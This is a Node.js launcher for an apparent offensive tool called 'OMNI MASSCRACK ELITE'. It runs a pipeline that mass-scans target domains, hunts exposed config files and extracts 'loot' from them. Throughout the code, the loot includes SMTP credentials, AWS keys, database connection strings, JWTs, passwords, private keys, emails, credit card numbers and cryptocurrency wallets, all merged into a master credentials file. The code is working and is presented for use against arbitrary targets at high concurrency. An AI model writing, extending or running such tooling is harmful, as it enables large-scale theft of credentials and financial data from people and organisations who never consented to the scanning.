#!/usr/bin/env node
/**
 * ⚡ OMNI MASSCRACK ELITE — LAUNCHER v7.0
 *
 * Usage:
 *   node masscrack-elite.js <targets.txt>     → Full pipeline (recon → extract)
 *   node masscrack-elite.js --extract <dir>    → Extract only on existing job
 *   node masscrack-elite.js --hunt <subs.txt>  → Config hunt on subdomains
 *   node masscrack-elite.js --all-extract      → Extract all existing jobs
 *   node masscrack-elite.js --merge            → Merge all results into resultats/
 */

const { spawn } = require('child_process');
const fs = require('fs');
const path = require('path');

const OUTPUT_DIR = '/home/mass/pentest/omni/output';
const RESULTATS_DIR = path.join(OUTPUT_DIR, 'resultats');
const MASSCRACK_DIR = path.join(OUTPUT_DIR, 'masscrack');
const CONFIG_HUNTER_DIR = path.join(OUTPUT_DIR, 'config_hunter');

async function main() {
  const args = process.argv.slice(2);
  const cmd = args[0];

  if (!cmd || cmd === '--help' || cmd === '-h') {
    console.log(`
╔══════════════════════════════════════════════════════════╗
║  ⚡ OMNI MASSCRACK ELITE v7.0                        ║
║  SMTP Brut • AWS Keys • Wallets • JWT • DB Creds    ║
║  TruffleHog + Gitleaks + Whispers + detect-secrets   ║
║  Config Hunter + Deep Fetcher + 10-Phase Pipeline    ║
╚══════════════════════════════════════════════════════════╝

COMMANDS:
  node masscrack-elite.js <targets.txt>      Full pipeline (recon → loot extraction)
  node masscrack-elite.js --extract <dir>     Extract credentials from existing job
  node masscrack-elite.js --hunt <subs.txt>   Hunt config files on subdomains
  node masscrack-elite.js --all-extract       Extract ALL existing jobs
  node masscrack-elite.js --merge             Merge all results → resultats/
  node masscrack-elite.js --scan-creds <file> Deep scan a file/dir for all secrets

TOOLS IN PIPELINE:
  Phase 1-4: massdns + subfinder + httpx + katana + nuclei
  Phase 5:   AWS/SMTP/DB/Token grep + TruffleHog + Gitleaks
  Phase 6:   Mega Loot Extraction (passwords, emails, private keys)
  Phase 7-8: Structured JSON/MD reports + tar.gz archive
  Phase 9:   Loot Triage Engine (SHA256 dedup, severity classification)
  Phase 10:  ELITE EXTRACTOR v7 (deep fetch, wallets, JWT, cards + multi-tool)

INSTALLED TOOLS:
  Go:      nuclei, subfinder, httpx, katana, gau, ffuf, amass, gitleaks
  Python:  trufflehog, detect-secrets, whispers
  System:  massdns, nmap
    `);
    process.exit(0);
  }

  if (cmd === '--extract') {
    // Extract only on a specific job
    const jobDir = args[1];
    if (!jobDir || !fs.existsSync(jobDir)) {
      console.error('Usage: --extract <job_directory>');
      process.exit(1);
    }
    const MasscrackExtractorV7 = require('./modules/masscrack-extractor-v7');
    const e = new MasscrackExtractorV7({ deepFetch: true, concurrency: 30 });
    const r = await e.extract(jobDir);
    console.log('\n📊 Summary:');
    console.log(JSON.stringify(r.summary, null, 2));

  } else if (cmd === '--all-extract') {
    // Extract ALL existing jobs
    const MasscrackExtractorV7 = require('./modules/masscrack-extractor-v7');
    const e = new MasscrackExtractorV7({ deepFetch: true, concurrency: 20 });
    await e.extractAll();

  } else if (cmd === '--hunt') {
    // Run config hunter
    const subsFile = args[1];
    if (!subsFile || !fs.existsSync(subsFile)) {
      console.error('Usage: --hunt <subdomains_file>');
      process.exit(1);
    }
    const ConfigHunter = require('./modules/config-hunter');
    const h = new ConfigHunter({ concurrency: 40 });
    await h.hunt(subsFile);

  } else if (cmd === '--merge') {
    // Merge all results into the resultats directory
    await mergeAllResults();

  } else if (cmd === '--scan-creds') {
    // Standalone deep scan
    const target = args[1];
    if (!target || !fs.existsSync(target)) {
      console.error('Usage: --scan-creds <file_or_directory>');
      process.exit(1);
    }
    await deepScan(target);

  } else if (fs.existsSync(cmd)) {
    // Full pipeline: targets.txt
    console.log(`🚀 Lancement pipeline complet sur: ${cmd}`);
    const MassCrackerPro = require('./modules/mass-cracker-pro');
    const mc = new MassCrackerPro(MASSCRACK_DIR);
    const job = await mc.startJob(cmd, {
      enableNuclei: true,
      enableCrawl: true,
      enableSecrets: true,
      enableAws: true,
      enableSmtp: true,
      httpxThreads: 400,
      subfinderThreads: 250,
    });
    console.log(`\n✅ Job démarré: ${job.jobId}`);
    console.log(`📁 WorkDir: ${job.workDir}`);
    console.log(`📊 Status: ${job.status}`);

  } else {
    console.error(`Fichier non trouvé ou commande invalide: ${cmd}`);
    process.exit(1);
  }
}

async function mergeAllResults() {
  console.log('🔄 Merge de tous les résultats...');

  const mergedDir = path.join(RESULTATS_DIR, 'extraction_elite_v7');
  fs.mkdirSync(mergedDir, { recursive: true });

  const all = {
    smtp: new Set(),
    aws: new Set(),
    db: new Set(),
    jwt: new Set(),
    apiKeys: new Set(),
    passwords: new Set(),
    privateKeys: new Set(),
    emails: new Set(),
    cards: new Set(),
    wallets: { btc: new Set(), eth: new Set(), xmr: new Set(), sol: new Set(), xrp: new Set(), ltc: new Set(), doge: new Set() },
    raw: [],
  };

  // Merge masscrack extracted_v7
  const jobs = fs.readdirSync(MASSCRACK_DIR).filter(f => f.startsWith('mc_') && fs.statSync(path.join(MASSCRACK_DIR, f)).isDirectory());
  for (const job of jobs) {
    const extDir = path.join(MASSCRACK_DIR, job, 'extracted_v7');
    if (!fs.existsSync(extDir)) continue;

    const files = {
      smtp: 'SMTP_CREDENTIALS_BRUTES.txt',
      aws: 'AWS_KEYS.txt',
      db: 'DATABASE_CONNECTIONS.txt',
      jwt: 'JWT_TOKENS.txt',
      apiKeys: 'API_KEYS.txt',
      passwords: 'PASSWORDS_BRUTS.txt',
      privateKeys: 'PRIVATE_KEYS.txt',
      emails: 'EMAILS.txt',
      cards: 'CREDIT_CARDS.txt',
    };

    for (const [k, f] of Object.entries(files)) {
      const fp = path.join(extDir, f);
      if (fs.existsSync(fp)) {
        try {
          fs.readFileSync(fp, 'utf8').split('\n').filter(l => l.trim()).forEach(l => all[k].add(l.trim()));
        } catch {}
      }
    }

    const wf = { btc: 'WALLETS_BTC.txt', eth: 'WALLETS_ETH.txt', xmr: 'WALLETS_XMR.txt',
                 sol: 'WALLETS_SOL.txt', xrp: 'WALLETS_XRP.txt', ltc: 'WALLETS_LTC.txt', doge: 'WALLETS_DOGE.txt' };
    for (const [coin, f] of Object.entries(wf)) {
      const fp = path.join(extDir, f);
      if (fs.existsSync(fp)) {
        try {
          fs.readFileSync(fp, 'utf8').split('\n').filter(l => l.trim()).forEach(l => all.wallets[coin].add(l.trim()));
        } catch {}
      }
    }
  }

  // Merge config hunter results
  if (fs.existsSync(CONFIG_HUNTER_DIR)) {
    for (const f of fs.readdirSync(CONFIG_HUNTER_DIR)) {
      const fp = path.join(CONFIG_HUNTER_DIR, f);
      if (f.endsWith('.txt') && fs.statSync(fp).isFile()) {
        try {
          const content = fs.readFileSync(fp, 'utf8');
          all.raw.push(...content.split('\n').filter(l => l.trim()));
        } catch {}
      }
    }
  }

  // Write merged files
  for (const [k, data] of Object.entries(all)) {
    if (k === 'wallets') {
      for (const [coin, set] of Object.entries(data)) {
        if (set.size > 0) {
          fs.writeFileSync(path.join(mergedDir, `WALLETS_${coin.toUpperCase()}.txt`), [...set].join('\n'));
        }
      }
    } else if (k === 'raw') {
      if (data.length > 0) {
        fs.writeFileSync(path.join(mergedDir, 'CONFIG_HUNTER_RAW.txt'), data.join('\n'));
      }
    } else if (data.size > 0) {
      fs.writeFileSync(path.join(mergedDir, `${k.toUpperCase()}.txt`), [...data].join('\n'));
    }
  }

  // ALL credentials master
  const allCreds = new Set([
    ...all.smtp, ...all.aws, ...all.db, ...all.jwt,
    ...all.apiKeys, ...all.passwords, ...all.privateKeys,
    ...all.emails, ...all.cards,
  ]);
  if (allCreds.size > 0) {
    fs.writeFileSync(path.join(mergedDir, 'ALL_CREDENTIALS_MASTER.txt'), [...allCreds].join('\n'));
  }

  const summary = {
    timestamp: new Date().toISOString(),
    total_creds: allCreds.size,
    breakdown: {
      smtp: all.smtp.size,
      aws: all.aws.size,
      db: all.db.size,
      jwt: all.jwt.size,
      api_keys: all.apiKeys.size,
      passwords: all.passwords.size,
      private_keys: all.privateKeys.size,
      emails: all.emails.size,
      cards: all.cards.size,
      wallets: Object.fromEntries(Object.entries(all.wallets).map(([k, v]) => [k, v.size])),
    },
  };

  fs.writeFileSync(path.join(mergedDir, 'MASTER_SUMMARY.json'), JSON.stringify(summary, null, 2));
  console.log(`\n✅ Merge terminé: ${mergedDir}/`);
  console.log(`   ${allCreds.size} credentials au total`);
}

async function deepScan(target) {
  const MasscrackExtractorV7 = require('./modules/masscrack-extractor-v7');
  const e = new MasscrackExtractorV7({ deepFetch: false, concurrency: 1 });

  // Scan the target as if it were a workDir
  const outDir = '/tmp/masscrack_deepscan';
  fs.mkdirSync(outDir, { recursive: true });

  if (fs.statSync(target).isDirectory()) {
    // Copy file list to scan
    const files = [];
    const walk = (dir) => {
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory() && entry.name !== 'node_modules') walk(full);
        else if (entry.isFile() && entry.size < 10 * 1024 * 1024) files.push(full);
      }
    };
    walk(target);
    console.log(`Scanning ${files.length} files...`);
    for (const f of files) {
      const rel = path.relative(target, f);
      const dest = path.join(outDir, rel);
      fs.mkdirSync(path.dirname(dest), { recursive: true });
      fs.copyFileSync(f, dest);
    }
  } else {
    fs.copyFileSync(target, path.join(outDir, path.basename(target)));
  }

  const results = await e._deepParse(outDir, []);
  const wallets = await e._extractWallets(outDir, []);
  console.log('\n📊 Results:');
  console.log(JSON.stringify({ parsed: Object.fromEntries(Object.entries(results).map(([k, v]) => [k, v.length])), wallets: Object.fromEntries(Object.entries(wallets).map(([k, v]) => [k, v.length])) }, null, 2));
}

main().catch(err => {
  console.error('FATAL:', err.message);
  process.exit(1);
});